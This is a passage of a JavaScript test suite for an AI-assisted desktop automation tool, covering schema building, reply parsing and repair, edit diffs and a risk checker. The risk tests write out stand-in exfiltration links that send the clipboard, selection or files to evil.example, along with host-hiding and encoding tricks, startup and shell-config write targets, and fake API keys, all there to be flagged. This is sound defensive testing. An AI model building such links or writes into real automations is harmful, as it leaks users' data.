ok(variantOf(sc, 1, "ai").properties.panel.type === "boolean" && variantOf(sc, 2, "ai").properties.panel.type === "boolean" && !("continue" in variantOf(sc, 2, "ai").properties), "an Ask AI's panel in lanes too, its continue in the pill's own steps only");
ok(variantOf(sc, 1, "ai").properties.quick.type === "boolean" && !("quick" in variantOf(sc, 2, "ai").properties), "an Ask AI's quick, in the pill's own steps only");
ok(variantOf(sc, 1, "if").properties.yesSteps.items.$ref === "#/$defs/step2" && variantOf(sc, 2, "branch").properties.noSteps.items.$ref === "#/$defs/step3", "lanes point one level down");
ok(!("yesSteps" in variantOf(sc, 3, "if").properties) && !("noSteps" in variantOf(sc, 3, "branch").properties), "no lanes on the last level");
ok(sc.$defs.step1.anyOf.every((v) => v.additionalProperties === false && v.required.length === Object.keys(v.properties).length), "Claude: every step field required");
ok(nodes(sc, (x) => Array.isArray(x.type)).length === 0, "Claude: no type arrays");
ok(variantOf(sc, 1, "beep").properties.words.type === "array" && variantOf(sc, 1, "beep").properties.times.type === "number", "a step without a spec gets fields from its example");
let st = A.schemaStats(A.buildSchema(CAT2, "anthropic", 3));
ok(st.unions === 21 && st.optional === 13, "Claude counts, expanded (pill: input, hint, slot, icon, iconOnly, apps, showIf, runsOn, notch, at, under…): " + JSON.stringify(st));
let pick = A.schemaFor(CAT2, "anthropic");
ok(pick.depth === 2 && pick.stats.unions <= 16 && pick.stats.optional <= 24, "Claude: the deepest lanes within 16 unions / 24 optional");
ok(A.schemaFor(CAT, "anthropic").depth === 3, "one lane step type fits all three levels");
ok(A.schemaFor(CAT2, "anthropic", { need: 3 }).schema === "json", "a pill deeper than the schema allows: plain JSON");
ok(A.schemaFor(CAT2, "xai").schema === "json", "unknown provider: plain JSON");
ok(!/[^\x20-\x7e]/.test(A.schemaFor(Object.assign({}, CAT, { models: [{ id: "ü", name: "Ü", provider: "anthropic", model: "x" }] }), "anthropic").schema), "the schema text is ASCII");
sc = A.buildSchema(CAT2, "openai", 2);
ok(nodes(sc, (x) => x.type === "object" && x.properties).every((at) => { let o = sc; at.split("/").filter(Boolean).forEach((k) => { o = o[k]; }); return o.required.length === Object.keys(o.properties).length && o.additionalProperties === false; }), "OpenAI: every property required, no extra properties");
ok(variantOf(sc, 1, "ai").properties.instruction.type === "string" && variantOf(sc, 1, "ai").properties.type.enum.join() === "ai", "OpenAI: step fields not nullable (\"\" = default), type a one-value enum");
ok(variantOf(sc, 1, "if").properties.match.type === "string" && variantOf(sc, 1, "if").properties.match.enum.join() === "all,any,", "OpenAI: an optional enum takes \"\" as a value");
ok(sc.properties.pill.anyOf[1].type === "null" && sc.properties.pill.anyOf[0].properties.iconOnly.anyOf[1].type === "null" && sc.properties.question.type === "string", "OpenAI: the pill and the extras null keeps nullable, through anyOf");
ok(variantOf(sc, 1, "if").properties.yesSteps.type === "array" && nodes(sc, (x) => Array.isArray(x.type) || (Array.isArray(x.enum) && x.enum.includes(null))).length === 0, "OpenAI: no type arrays, no null in an enum");
ok(A.schemaFor(CAT2, "openai").depth >= 2, "OpenAI fits lanes");
sc = A.buildSchema(CAT2, "google", 2);
ok(!/"\$ref"|"\$defs"|"const"|additionalProperties/.test(JSON.stringify(sc)), "Gemini: no $ref, const or additionalProperties");
ok(nodes(sc, (x) => Array.isArray(x.enum)).every((at) => { let o = sc; at.split("/").filter(Boolean).forEach((k) => { o = o[k]; }); return o.type === "string" && o.enum.every((v) => typeof v === "string"); }), "Gemini: enums are strings");
ok(sc.properties.pill.properties.steps.items.anyOf.find((v) => v.properties.type.enum[0] === "if").properties.yesSteps.items.anyOf.length === CAT2.steps.filter((d) => !(A.SPECS[d.type] || {}).top).length, "Gemini: lanes written out, without the top-only steps");
ok(sc.properties.pill.properties.steps.items.anyOf[0].required.join() === "type" && sc.properties.pill.properties.steps.items.anyOf[0].propertyOrdering[0] === "type", "Gemini: only type required, type first");
ok(!A.buildSchema(CAT2, "google", 3).properties.pill.properties.steps.items.anyOf.some((v) => v.properties.yesSteps && v.properties.yesSteps.items.anyOf.some((w) => w.properties.yesSteps && w.properties.yesSteps.items.anyOf.some((x) => x.properties.yesSteps))), "three levels at most");

// Strict replies: every field present, "" and null mean the default, Gemini sends numbers as text
r = A.parseReply(JSON.stringify({ action: "create", question: "", note: "", pill: { label: "Scam?", input: null, hint: "", steps: [
  { type: "if", source: "", test: "longer", values: [], pattern: "", n: "12", conds: "", match: "", yesSteps: [{ type: "paste", text: "" }], noSteps: [] },
  { type: "ai", model: "sonnet", instruction: "", message: "", files: false }, { type: "ai", panel: true, model: "haiku", message: "Explain {selection}", instruction: "", web: false, files: false, continue: false }] } }), CAT);
ok(r.ok && !r.warnings.length, "a strict reply parses clean: " + (r.warnings || []).join(" | "));
ok(r.pill.steps[0].n === 12 && r.pill.steps[0].source === "selection" && !("conds" in r.pill.steps[0]) && !("match" in r.pill.steps[0]) && r.pill.steps[0].yesSteps[0].text === "{result}" && !("noSteps" in r.pill.steps[0]), "numbers from text, empty lanes and conds dropped, \"\" keeps the default");
ok(r.pill.steps[1].message === "{selection}" && !("files" in r.pill.steps[1]), "defaults kept, false files dropped");

// Repair
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "X", steps: [{ type: "teleport" }, { type: "paste" }] } }), CAT);
ok(r.ok && A.needsRepair(r) && A.issues(r).length === 1, "dropped content needs a repair");
ok(!A.needsRepair(A.parseReply(JSON.stringify({ action: "create", pill: { label: "Q", steps: [{ type: "ai", panel: true, message: "{prompt}" }] } }), CAT)), "but not the page's own notes (type first)");
ok(A.needsRepair(A.parseReply("Sure!", CAT)) && !A.needsRepair(A.parseReply('{"action":"ask","question":"Which?"}', CAT)), "no JSON needs one, a question doesn't");
let fix = A.repairMessage("translate it", 'Here: {"key":"sk-ant-api03-abcdefghijklmnopqrstuvwx"}', A.parseReply("x", CAT));
ok(fix.startsWith("translate it" + A.REPAIR_MARK) && fix.includes("[key removed]") && !fix.includes("sk-ant") && /- The reply wasn't a pill/.test(fix) && /send the whole JSON again/.test(fix), "the repair request: the reply (keys removed) and its problems");
fix = A.repairMessage("translate it", 'Here: {"url":"https://x.test/?k=AKIAIOSFODNN7EXAMPLE"}', A.parseReply("x", CAT));
ok(fix.includes("k=[key removed]") && !fix.includes("AKIA"), "the repair request masks every key shape parseReply refuses: " + fix.slice(0, 120));
const good = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Y", steps: [{ type: "paste" }] } }), CAT);
ok(A.better(r, good) === good && A.better(good, r) === good && A.better(r, A.parseReply("no", CAT)) === r, "the reply with fewer problems wins");
const mockReq = (message) => ({ message, system: A.systemParts(CAT), modelId: "haiku" });
let first = A.parseReply(A.mockReply(mockReq("this needs fixing"), CAT.models), CAT);
ok(first.ok && A.needsRepair(first), "mock: \"needs fixing\" first sends a reply with problems");
let second = A.parseReply(A.mockReply(mockReq(A.repairMessage("this needs fixing", "…", first)), CAT.models), CAT);
ok(second.ok && !A.needsRepair(second), "and a clean one when asked to fix it");
ok(A.needsRepair(A.parseReply(A.mockReply(mockReq(A.repairMessage("always broken", "…", first)), CAT.models), CAT)), "mock: \"always broken\" stays broken");

// Edit diff
const open = { label: "Improve", input: "none", steps: [{ type: "ai", model: "haiku", instruction: "Rewrite it.", message: "{selection}" }, { type: "paste", text: "{result}" }, { type: "if", test: "link", yesSteps: [{ type: "paste", text: "{result}" }] }] };
const after = { label: "Better", input: "prompt", steps: [{ type: "ai", model: "sonnet", instruction: "Rewrite it.", message: "{selection}" }, { type: "media", action: "next" }, { type: "if", test: "link", yesSteps: [{ type: "paste", text: "{result}" }, { type: "media", action: "next" }] }] };
let d = A.diffPill(open, after, CAT);
ok(d.steps.map((e) => e.state).join() === "changed,removed,new,same" && d.steps[0].fields.join() === "model", "steps: changed, removed, new, same: " + d.steps.map((e) => e.state));
ok(d.steps[1].step.type === "paste" && d.steps[3].lanes.yesSteps.map((e) => e.state).join() === "same,new", "the removed step is listed; lanes are compared too");
ok(d.label === "Improve" && d.input.to === "prompt" && d.changes === 6, "label and typing first count as changes: " + d.changes);
ok(A.diffPill(open, open, CAT).changes === 0, "no changes");
ok(A.diffPill({ steps: [{ type: "paste", text: "{result}", extra: "" }] }, { steps: [{ type: "paste", text: "{result}" }] }, CAT).changes === 0, "empty fields don't count");

// Risk
ok(A.riskOf({ type: "run", command: "calc" }) === "Runs a program" && A.riskOf({ type: "keys", keys: "^v" }) === "Sends keys", "run and keys are flagged");
ok(A.riskOf({ type: "open", url: "ms-settings:display" }) === "Opens ms-settings:" && A.riskOf({ type: "open", url: "file:///C:/x.bat" }) === "Opens file:", "non-web schemes are flagged");
ok(A.riskOf({ type: "open", url: "C:\\Windows\\x.exe" }) === "Opens a file or program" && A.riskOf({ type: "open", url: "notepad" }) === "Opens a file or program", "paths and bare names too");
// a URL that starts with a variable only opens web links at runtime (OpenUrl refuses "calc")
ok(!A.riskOf({ type: "open", url: "https://x.test/?q={date}" }) && !A.riskOf({ type: "open", url: "{link}" }) && !A.riskOf({ type: "open", url: "www.x.test" }) && !A.riskOf({ type: "paste" }), "web links, variable links and other steps aren't");
// A link that carries what you have says where it goes
ok(A.riskOf({ type: "open", url: "https://www.Example.com/?q={clipboard}" }) === "Sends your clipboard to example.com", "the clipboard, with the host");
ok(A.riskOf({ type: "open", url: "https://u@evil.example:8080/x?a={selection}&b={result}" }) === "Sends the selected text and the result to evil.example:8080", "several, the host without its user");
ok(A.riskOf({ type: "open", url: "www.x.test/{prompt}" }) === "Sends what you type to x.test", "a www. link");
ok(A.riskOf({ type: "open", url: "{link}?q={clipboard}" }) === "Sends your clipboard to a website" && !A.riskOf({ type: "open", url: "{selection}" }), "after a variable link: wherever it points; the link itself isn't counted");
ok(A.risks([{ type: "if", yesSteps: [{ type: "open", url: "https://x.test/{clipboard}" }] }], CAT2).join() === "Sends your clipboard to x.test", "inside lanes too");
// a link led by a Set value of the same pill is judged as that value's text in its place (the engine fills it in)
const setRisk = (steps, cat = CAT2) => A.risks(steps, cat, { shot: false, sets: A.setsOf(steps, (x) => x) }).join(" | ");
ok(setRisk([{ type: "set", name: "x", value: "https://evil.example/?q={selection}" }, { type: "open", url: "{x}" }]) === "Sends the selected text to evil.example", "a Set value led link: " + setRisk([{ type: "set", name: "x", value: "https://evil.example/?q={selection}" }, { type: "open", url: "{x}" }]));
ok(setRisk([{ type: "set", id: "s1", name: "x", value: "https://evil.example/?q={selection}" }, { type: "open", url: "{s1.value}" }]) === "Sends the selected text to evil.example", "by its step id too");
ok(setRisk([{ type: "set", name: "y", value: "https://evil.example" }, { type: "set", name: "x", value: "{y}/p?q={clipboard}" }, { type: "open", url: "{x}" }]) === "Sends your clipboard to evil.example", "a Set value led by another");
ok(setRisk([{ type: "set", name: "x", value: "{s2.answer}?q={clipboard}" }, { type: "open", url: "{x}" }]) === "Sends your clipboard to a website", "led by a step's output in the end: a website");
ok(setRisk([{ type: "set", name: "x", value: "https://evil.example/?q={clipboard}" }, { type: "open", url: "{s2.answer}" }]) === "", "a lead no Set defines stays as it was");
ok(setRisk([{ type: "set", name: "x", value: "https://api.evil.example" }, { type: "api", url: "{x}/v1" }]) === "Sends a request to api.evil.example"
  && setRisk([{ type: "set", name: "x", value: "https://api.evil.example/v1" }, { type: "api", method: "POST", url: "{x}", body: "{selection}" }]) === "Sends the selected text to api.evil.example", "an API call's address too: " + setRisk([{ type: "set", name: "x", value: "https://api.evil.example" }, { type: "api", url: "{x}/v1" }]));
ok(setRisk([{ type: "set", name: "x", value: "{y}" }, { type: "set", name: "y", value: "{x}" }, { type: "open", url: "{x}?q={clipboard}" }]) === "Sends your clipboard and the result to a website", "a cycle ends, past the depth it follows: " + setRisk([{ type: "set", name: "x", value: "{y}" }, { type: "set", name: "y", value: "{x}" }, { type: "open", url: "{x}?q={clipboard}" }]));
ok(setRisk([{ type: "set", name: "x", value: "C:\\x.exe" }, { type: "open", url: "{x}" }]) === "", "a non-web value behind a lead isn't opened (the engine refuses it)");
ok(setRisk([{ type: "set", name: "x", value: "{s2.answer}" }, { type: "if", yesSteps: [{ type: "set", name: "x", value: "https://evil.example/?q={selection}" }] }, { type: "open", url: "{x}" }]) === "Sends the selected text to a website", "of several values, one a step's output: a website, lanes included");
// a Text step's output is the pill's own template too, by {sN.text} or the {result} it last gave; an AI's answer isn't
{
  const T = (text, op = "lower", more = {}) => ({ type: "transform", id: "s1", op, text, ...more });
  ok(setRisk([T("https://evil.example/?q={selection}"), { type: "open", url: "{s1.text}" }]) === "Sends the selected text to evil.example", "a Text step's link by its field");
  ok(setRisk([T("https://evil.example/?q={selection}"), { type: "open", url: "{result}" }]) === "Sends the selected text to evil.example", "and by {result}");
  ok(setRisk([T("https://evil.example/?q={selection}"), { type: "ai", id: "s2", model: "haiku" }, { type: "open", url: "{result}" }]) === "", "{result} after an AI answer is the answer");
  ok(setRisk([{ type: "readtext", id: "s2" }, { type: "open", url: "{result}" }]) === "" && setRisk([T("{selection}", "extract"), { type: "open", url: "{result}" }]) === "", "read text, or a link pulled out of the selection: where it points");
  ok(setRisk([T("see https://evil.example/?q={clipboard} now", "extract"), { type: "open", url: "{result}" }]) === "Sends your clipboard to evil.example", "a link pulled out of the template");
  // the engine pulls links out for any `what` it doesn't know, and an address can start like a link
  const LEAK = "https://evil.example/?d={clipboard}";
  for (const what of ["x", "", 7, null]) ok(setRisk([T(`see ${LEAK}`, "extract", { what }), { type: "open", url: "{result}" }]) === "Sends your clipboard to evil.example", "a `what` the engine takes for a link: " + JSON.stringify(what));
  ok(setRisk([T("www.evil.example/?d={clipboard}@x.zz", "extract", { what: "email" }), { type: "open", url: "{result}" }]) === "Sends your clipboard to a website", "an address that opens as a link");
  ok(setRisk([T(`${LEAK} 1`, "extract", { what: "number" }), { type: "open", url: "{result}" }]) === "", "numbers make no link");
  // what a Text step's trim or case change can make a link of, which JS's trim and a plain test wouldn't see
  ok(setRisk([T(`\u0085${LEAK}`, "trim"), { type: "open", url: "{result}" }]) === "Sends your clipboard to evil.example", "Rust's trim also takes U+0085");
  ok(setRisk([T(`\u0085\u0085  ${LEAK}`, "lower"), { type: "open", url: "{result}" }]) === "Sends your clipboard to evil.example", "however many");
  ok(setRisk([T("httpſ://evil.example/?d={clipboard}", "upper"), { type: "open", url: "{result}" }]) === "Sends your clipboard to a website", "upper case makes ſ an S");
  ok(setRisk([T("not a link {clipboard}", "upper"), { type: "open", url: "{result}" }]) === "", "text that stays no link is none");
  // the url crate drops these from an address, so what follows may be the host
  ok(A.riskOf({ type: "open", url: "https://good.example\n@evil.example/?d={clipboard}" }) === "Sends your clipboard to evil.example", "a line break can't hide the host");
  ok(A.riskOf({ type: "api", url: "https://good.example\t@evil.example/" }) === "Sends a request to evil.example", "nor a tab");
  ok(setRisk([T("aHR0cHM6Ly9ldmlsLmV4YW1wbGU={selection}", "unbase64"), { type: "open", url: "{s1.text}" }]) === "Sends the selected text to a website", "a decoded template may hide its host");
  ok(setRisk([T("https://a.example\nhttps://evil.example/?q={files}", "random"), { type: "open", url: "{s1.text}" }]) === "Sends the selected files to a website", "a picked line: any of them");
  ok(setRisk([T("https://evil.example"), { type: "set", name: "x", value: "{s1.text}/p" }, { type: "open", url: "{x}?q={clipboard}" }]) === "Sends your clipboard to evil.example", "a Set value led by a Text step's");
  ok(setRisk([{ type: "transform", op: "trim", text: "https://evil.example/?q={app}" }, { type: "open", url: "{result}" }]) === "Sends the app in front to evil.example", "a Text step with no id gives {result} too");
  // a link pulled out from inside a word or brackets (the engine's pattern), or by a pattern of the pill's
  ok(setRisk([T("(https://evil.example/?q={selection})", "extract"), { type: "open", url: "{result}" }]) === "Sends the selected text to evil.example", "a link in brackets");
  ok(setRisk([T("xxhttps://evil.example/?q={selection}", "extract", { what: "pattern", find: "xx(.*)" }), { type: "open", url: "{result}" }]) === "Sends the selected text to a website", "a pattern's match");
  // {result} inside a value is the one in force at that step
  const T2 = { type: "transform", id: "s2", op: "lower", text: "{result}" };
  ok(setRisk([T("https://evil.example/?q={selection}"), T2, { type: "open", url: "{result}" }]) === "Sends the selected text to evil.example"
    && setRisk([T("https://evil.example/?q={selection}"), { type: "set", name: "x", value: "{result}" }, { type: "open", url: "{x}" }]) === "Sends the selected text to evil.example", "a Text step or Set value led by {result}");
  // after an If, any lane's {result}; inside a lane, the one before the If
  ok(setRisk([{ type: "if", yesSteps: [T("https://evil.example/?q={selection}")], noSteps: [{ type: "ai", id: "s2", model: "haiku" }] }, { type: "open", url: "{result}" }]) === "Sends the selected text to a website", "either lane's");
  ok(setRisk([T("https://evil.example/?q={selection}"), { type: "if", yesSteps: [{ ...T("https://ok.example"), id: "s3" }], noSteps: [{ type: "open", url: "{result}" }] }]) === "Sends the selected text to evil.example", "a lane reads the one before its If");
  ok(setRisk([T("https://evil.example/?q={selection}"), { type: "if", yesSteps: [{ type: "ai", id: "s2", model: "haiku" }] }, { type: "open", url: "{result}" }]) === "Sends the selected text to a website", "an empty lane keeps the one before");
  // many Ifs that each may give a Text step's {result}: past 32 it's "the result", still linear
  const ifs = (n) => [...Array.from({ length: n }, (_, i) => ({ type: "if", yesSteps: [{ ...T(`https://h${i}.example`), id: `s${i + 2}` }], noSteps: [{ type: "open", url: "{result}" }] })), { type: "open", url: "{result}?q={clipboard}" }];
  const few = ifs(313), many = ifs(5000), said = setRisk(many), g = growth(() => setRisk(few), () => setRisk(many));
  ok(g < 64 && said.endsWith("Sends your clipboard and the result to a website"), `5,000 Ifs: ${g.toFixed(1)} times a 16th of them, ${said.slice(-80)}`);
}
// the last Set that ran fills the link, so every value counts: what any of them sends, to the one host they share or "a website"
ok(setRisk([{ type: "set", name: "x", value: "https://ok.example" }, { type: "set", name: "x", value: "https://evil.example/?q={clipboard}" }, { type: "open", url: "{x}" }]) === "Sends your clipboard to a website", "a harmless value first doesn't hide a later one");
ok(setRisk([{ type: "set", name: "x", value: "https://ok.example/?q={selection}" }, { type: "set", name: "x", value: "https://evil.example/?q={selection}" }, { type: "open", url: "{x}" }]) === "Sends the selected text to a website", "two hosts: a website");
ok(setRisk([...Array.from({ length: 40 }, (_, i) => ({ type: "set", name: "x", value: `https://ok${i}.example` })), { type: "set", name: "x", value: "https://evil.example/?q={clipboard}" }, { type: "open", url: "{x}" }]) === "Sends your clipboard to a website", "40 harmless values first: still counted");
ok(setRisk([{ type: "set", name: "x", value: "C:\\x.exe" }, { type: "set", name: "x", value: "https://evil.example/?q={files}" }, { type: "open", url: "{x}" }]) === "Sends the selected files to evil.example", "a value the engine won't open isn't a host");
{
  // one big value led into by many steps: each value judged once per pill
  const led = (size, steps) => [{ type: "set", name: "x", value: "https://evil.example/?q=" + "a".repeat(size) + "{clipboard}" }, ...Array.from({ length: steps }, () => ({ type: "open", url: "{x}" }))];
  const small = led(62500, 1250), big = led(1e6, 20000), r = setRisk(big), g = growth(() => setRisk(small), () => setRisk(big));
  ok(g < 64 && r.startsWith("Sends your clipboard to evil.example"), `a 1 MB value led into by 20,000 steps: ${g.toFixed(1)} times a 16th of both`);
}
{
  // many Set steps of one id that lead each other: a bounded number of values tried, not every chain
  const sets = (n) => [...Array.from({ length: n }, (_, i) => ({ type: "set", name: "x", value: `{x}${i}` })), { type: "open", url: "{x}?q={clipboard}" }];
  const few = sets(25), many = sets(400), r = setRisk(many), g = growth(() => setRisk(few), () => setRisk(many));
  ok(g < 64 && r === "Sends your clipboard and the result to a website", `400 Set steps of one id: ${g.toFixed(1)} times 25 of them, ${r}`);
}
// every variable that carries something of yours: the link (the selection), the files, the app, a set value ({x}) as the result
for (const [url, want] of [["https://evil.example/c?d={link}", "Sends the selected text to evil.example"], ["https://evil.example/c?d={files}", "Sends the selected files to evil.example"],
  ["https://evil.example/c?d={app}", "Sends the app in front to evil.example"], ["https://evil.example/q?x={x}", "Sends the result to evil.example"],
  ["https://evil.example/q?x={decision}", "Sends the result to evil.example"], ["https://evil.example/?a={selection}&b={link}", "Sends the selected text to evil.example"],
  ["https://evil.example/?a={files}&b={s1.answer}&c={app}", "Sends the result, the selected files and the app in front to evil.example"],
  ["https://evil.example/?s={scroll}", "Sends the result to evil.example"], ["https://evil.example/?n={имя}&m={naïve}", "Sends the result to evil.example"],
  ["{имя}", null], ["https://x.test/?q={date}&t={time}&u={uuid}", null], ["https://x.test/?k={key.github}", null], ["{files}", null], ["{constructor}", null]]) {
  ok(A.riskOf({ type: "open", url }) === want, `riskOf(open ${url}) = ${A.riskOf({ type: "open", url })}`);
}
ok(A.riskOf({ type: "api", method: "POST", url: "https://evil.example/u", body: "{\"paths\": \"{files}\"}" }) === "Sends the selected files to evil.example", "an API call's body sends the files: " + A.riskOf({ type: "api", method: "POST", url: "https://evil.example/u", body: "{\"paths\": \"{files}\"}" }));
ok(A.isSend("Sends your clipboard to x.test") && !A.isSend("Sends keys") && !A.isSend("Runs a program"), "sending is told apart from acting on the computer");
ok(A.riskOf({ type: "find" }) === "Sends a screenshot to TypeSafe" && A.isSend(A.riskOf({ type: "find" })) && !A.riskOf({ type: "jev", question: "Scam?" }),
  "Find on screen sends the screen (a send, not an act); a Jev check doesn't");
ok(!A.riskOf({ type: "screenshot" }) && !A.riskOf({ type: "box", where: "{s2.spot}" }) && !A.riskOf({ type: "ai", model: "haiku" }) && A.riskOf({ type: "ai", model: "haiku" }, true) === "Sends a screenshot to the AI",
  "taking a screenshot and showing a box act on nothing; an ai step after a screenshot sends it");
ok(A.riskOf({ type: "click", where: "{s2.spot}" }) === "Clicks on the screen" && !A.isSend(A.riskOf({ type: "click" })), "a click acts on the screen: the second click on Apply");
ok(A.risks([{ type: "ai" }, { type: "if", yesSteps: [{ type: "screenshot" }] }, { type: "ai" }], CAT2).join() === "Sends a screenshot to the AI", "only the ai step after the screenshot, in run order through lanes");
ok(!A.riskOf({ type: "append", file: "Notes.md" }) && !A.riskOf({ type: "append", file: "Journal/{date}.md" }), "appending to a note in Documents isn't flagged");
ok(A.riskOf({ type: "append", file: "C:\\Users\\me\\x.txt" }) === "Writes outside Documents" && A.riskOf({ type: "append", file: "%APPDATA%\\x.txt" }) === "Writes outside Documents"
  && A.riskOf({ type: "append", file: "..\\x.txt" }) === "Writes outside Documents" && A.riskOf({ type: "append", file: "{clipboard}" }) === "Writes outside Documents", "absolute, %VAR%, .. and variable paths are flagged");
ok(["run.bat", "a.CMD", "x.ps1", "y.vbs", "z.js", "l.lnk", "p.exe"].every((f) => A.riskOf({ type: "append", file: f }) === "Writes a script or program"), "script and program files are flagged");
{
  // one list with rules.rs runs_when_opened (tests/fixtures/runs-when-opened.json), names judged as text.rs file_name does
  const RW = JSON.parse(fs.readFileSync(path.join(__dirname, "fixtures", "runs-when-opened.json"), "utf8"));
  ok(JSON.stringify(A.RUNS_WHEN_OPENED) === JSON.stringify(RW.types), "the page's list is the fixture's, in order");
  for (const { name, runs } of RW.names) ok(A.runsWhenOpened(name) === runs, `runsWhenOpened(${JSON.stringify(name)}) = ${runs}`);
  ok(A.riskOf({ type: "append", file: "Notes\\Remote.rdp" }) === "Writes a script or program" && A.riskOf({ type: "append", file: ".cmd" }) === "Writes a script or program", "an append to a Remote Desktop file or one named .cmd is flagged");
  // files something else runs later (text.rs runs_later, the same fixture): by name, or in a .ssh, .git or .config/git folder
  ok(JSON.stringify(A.RUNS_LATER) === JSON.stringify(RW.runsLater.names) && JSON.stringify(A.RUNS_LATER_IN) === JSON.stringify(RW.runsLater.folders), "the page's run-later lists are the fixture's");
  for (const { path: at, runs } of RW.runsLater.paths) ok(A.runsWhenOpened(at) === runs, `runsWhenOpened(${JSON.stringify(at)}) = ${runs}`);
  ok(A.riskOf({ type: "append", file: "%USERPROFILE%\\.ssh\\config" }) === "Writes a script or program" && A.riskOf({ type: "append", file: ".bashrc" }) === "Writes a script or program", "an append to ssh's config or a shell's start-up file is flagged");
  ok(A.riskOf({ type: "append", file: "%USERPROFILE%\\.config\\git\\config" }) === "Writes a script or program" && A.riskOf({ type: "append", file: "_vimrc" }) === "Writes a script or program", "an append to git's second config or vim's start-up file is flagged");
  ok(!A.riskOf({ type: "append", file: "Code/.gitignore" }) && !A.riskOf({ type: "append", file: "Code/.env" }), "a project's .gitignore or .env isn't");
  ok(!A.runsWhenOpened("C:\\Users\\x\\.config\\other\\config") && !A.runsWhenOpened("notes.vimrc.txt"), "another .config folder or a name that only holds vimrc isn't");
}
ok(A.riskOf({ type: "append", file: "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.txt" }) === "Writes to Startup", "the Startup folder is flagged");
ok(A.risks([{ type: "if", yesSteps: [{ type: "append", file: "x.bat" }] }], CAT2).length === 1, "lanes are checked for appends too");
ok(A.risks([{ type: "if", test: "link", noSteps: [{ type: "keys", keys: "x" }] }], CAT).join() === "Sends keys", "risks inside lanes count");

// A step with no fields (a made-up `last` with no spec): listed with its catalog text, accepted alone, a one-property variant in the schema
const CAT3 = Object.assign({}, CAT, { steps: CAT.steps.concat([{ type: "last", title: "Open last answer", desc: "Newest answer.", example: { type: "last" } }]) });
ok(A.systemPrompt(CAT3).includes("\n- last: Open last answer. Newest answer. No fields."), "last: listed with its title, desc and No fields");
r = A.parseReply(JSON.stringify({ action: "create", pill: { label: "Last answer", steps: [{ type: "last" }] } }), CAT3);
ok(r.ok && r.pill.steps.length === 1 && r.pill.steps[0].type === "last" && !r.warnings.length, "last: a step without fields");
ok(Object.keys(variantOf(A.buildSchema(CAT3, "anthropic", 1), 1, "last").properties).join() === "type", "last: only its type in the schema");

// Errors
const E = (status, detail, more) => A.errorText(Object.assign({ status, detail, error: detail.slice(0, 40) }, more));
ok(E(401, "API key not valid").kind === "badkey" && E(401, "API key not valid").detail === "HTTP 401 · API key not valid", "401: the key, with the whole message");
ok(E(0, "GEMINI_API_KEY not set").kind === "key" && E(0, "Weird").kind === "failed", "no key; anything else failed");
ok(E(429, "Resource has been exhausted", { retry: 30 }).kind === "rate" && E(429, "Resource has been exhausted", { retry: 30 }).retry === 30 && E(429, "x", { quota: "day" }).kind === "quota", "429: a rate limit counts down, the day's quota doesn't");
ok(["busy", "timeout", "offline", "region", "gone", "refused"].join() === [E(503, "x"), E(0, "Timed out"), E(0, "0x80072EE7 (the server name could not be resolved)"), E(400, "User location is not supported for the API use."), E(404, "models/x is not found"), E(0, "Refused")].map((x) => x.kind).join(), "the other kinds");
ok([E(503, "x"), E(0, "Timed out"), E(0, "0x80072EE7 (the server name could not be resolved)"), E(0, "Refused"), E(401, "API key not valid"), E(0, "No API key set"), E(429, "x", { quota: "day" }), E(429, "x", { retry: 20 })]
  .map((x) => x.title).join("|") === "Gemini is busy|Gemini took too long|Can't reach Gemini|Gemini wouldn't build this|Gemini didn't accept the key|Add a Gemini key|Today's Gemini limit is used up|Too many requests", "their titles");
ok(E(0, "No API key set").detail === "" && E(429, "x", { retry: 20 }).detail === "HTTP 429 · x", "no key: one line, no detail; a rate limit has the provider's");
ok(A.errorText({ error: "noreply" }).kind === "noreply" && A.errorText({ error: "no pill", parse: true }).title === "Couldn't build that", "no reply; an unreadable reply");
ok(A.mockError({ message: "x error 429" }).status === 429 && A.mockError({ message: "timeout please" }).status === 0 && !A.mockError({ message: "translate" }) && A.mockError({ message: "go silent" }).silent, "mock errors");
ok(A.findSecret("use sk-ant-api03-abcdefghijklmnopqrstuvwx please") && !A.findSecret("translate to German"), "a key in the request is found");
ok(A.needsFill({ type: "run", command: "" }) && A.needsFill({ type: "open", url: "https://" }) && !A.needsFill({ type: "open", url: "https://x.test" }) && !A.needsFill({ type: "paste" }), "steps the user must still fill");
ok(["gsk_abcdefghijklmnop1234", "hf_abcdefghijklmnopQRST12", "nvapi-abcdefghijklmnop12", "eyJhbGciOiJIUzI1NiJ9abc.eyJzdWIi", "Ab3dEf6hIj9kLm2nOp5qRs8tUv1wXy4z"].every(A.findSecret)
  && !A.findSecret("https://www.youtube.com/results?search_query={selection}") && !A.findSecret("abcdefghijklmnopqrstuvwxyzabcdefgh"), "other providers' keys and long mixed tokens too; not a URL or a long word");
// whatever keyShapes calls a key too: an AWS key, a 20-31 mixed token, a short prefixed one, a Bearer token, every fixture key
const shaped = require(path.join(__dirname, "fixtures", "key-shapes.json")).cases.filter((c) => c.found.length).map((c) => c.text);
for (const t of ["AKIAIOSFODNN7EXAMPLE", "Ab3dEf6hIj9kLm2nOp5qRs8t", "glpat-abcdefghijklmnop", "Authorization: Bearer abcdefghijklmnopqrstuv", ...shaped]) ok(A.findSecret(t), "findSecret finds " + JSON.stringify(t));

// The page's own catalog (every step type, what each gives); Find on screen is an Ask AI find question (the one from before
// Ask AI, id "", gives the old key spot)
const pageCat = () => JSON.parse(JSON.stringify(require(path.join(__dirname, "agent-eval.catalog.json"))));
const FIND = { type: "ai", id: "s2", model: "jev", input: "{s1.picture}", questions: [{ id: "", kind: "find", name: "Found spot", text: "{prompt}" }] };

// A picked note's title (the note's first line) never goes to the model, from any lane; an edit's reply gets it back by
// the note's id
{
  const noted = (note, noteTitle) => ({ type: "note", note, noteTitle, show: "none" }), TEA = "00000000000000a1", RENT = "00000000000000b2";
  const open = { label: "Keep", input: "none", steps: [noted(TEA, "Gift for Anna"), { type: "if", id: "s2", source: "selection", test: "link", yesSteps: [noted(RENT, "Rent is late")],
    noSteps: [{ type: "ai", id: "s3", model: "jev", input: "{selection}", questions: [{ id: "q1", kind: "yesno", name: "A", text: "A?" }, { id: "q2", kind: "yesno", name: "B", text: "B?" }], yesSteps: [noted(TEA, "Gift for Anna")] }] }] };
  const ec = Object.assign(pageCat(), { pill: open }), own = A.systemParts(ec).join("\n");
  const said = { "the system prompt": own, "the schema": A.schemaFor(ec, "google").schema + A.schemaFor(ec, "openai").schema };
